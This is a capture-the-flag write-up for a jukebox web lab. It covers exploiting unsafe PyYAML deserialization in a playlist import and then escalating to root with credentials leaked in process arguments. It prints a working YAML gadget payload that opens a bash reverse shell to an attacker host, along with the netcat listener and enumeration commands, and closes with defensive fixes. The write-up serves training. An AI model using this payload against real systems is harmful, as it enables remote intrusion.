# Day 05 — Beach Bar

- **Domain:** Web Exploitation & Linux Boot2Root
- **Target:** Beach Bar Jukebox Web Application
- **Objective:** Exploit unsafe YAML deserialization in the jukebox playlist import feature for Remote Code Execution (RCE), then escalate privileges via cleartext credentials leaked in process arguments.

---

## Core Concepts

- **Unsafe YAML Deserialization (PyYAML):** Calling `yaml.load(data, Loader=yaml.Loader)` or `yaml.unsafe_load()` allows Python object instantiation tags (`!!python/object/apply:...`), turning YAML parsing directly into arbitrary command execution.
- **Process Argument Credential Leakage:** Passing passwords, API keys, or tokens on the command line (e.g., `myservice --password=...`) exposes them to any local user who runs `ps aux` or inspects `/proc/<pid>/cmdline`.

---

## Methodology & Workflow

1. **Enumeration:**
   ```bash
   nmap -sC -sV <TARGET_IP>
   ```
   Discover SSH (`22`) and the jukebox web service (`80`).
2. **Initial Access (Unsafe YAML RCE):**
   - Locate the playlist/song import feature accepting YAML input.
   - Craft a PyYAML gadget payload to execute a reverse shell:
     ```yaml
     !!python/object/apply:os.system
     args: ['bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1"']
     ```
   - Catch the shell with `nc -lvnp <PORT>` and capture the user flag.
3. **Privilege Escalation:**
   - Enumerate running processes:
     ```bash
     ps aux
     ```
   - Spot a root-owned process passing a password/credential in its CLI arguments.
   - Use the leaked credentials (`su root` or `ssh root@...`) to escalate and capture the root flag.

---

## Defensive Takeaways

- Always use `yaml.safe_load()` when parsing untrusted YAML in Python.
- Pass secrets to services via environment variables, protected configuration files (`0600`), or secret managers—never as command-line arguments.

---

[← Back to Index](../README.md)
